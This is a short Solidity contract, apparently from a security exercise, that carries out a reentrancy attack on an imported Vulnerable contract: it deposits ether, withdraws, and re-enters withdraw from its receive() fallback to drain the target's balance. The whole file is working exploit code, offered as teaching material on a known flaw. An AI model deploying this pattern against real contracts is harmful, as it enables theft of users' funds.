// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./Vulnerable.sol";

contract Attack {
    Vulnerable public vulnerable;

    constructor(address _vulnerable) {
        vulnerable = Vulnerable(_vulnerable);
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "Need 1 ETH");

        vulnerable.deposit{value: msg.value}();
        vulnerable.withdraw();
    }

    receive() external payable {
        if (address(vulnerable).balance >= 1 ether) {
            vulnerable.withdraw();
        }
    }
}

// PART 4 — Security Exercise 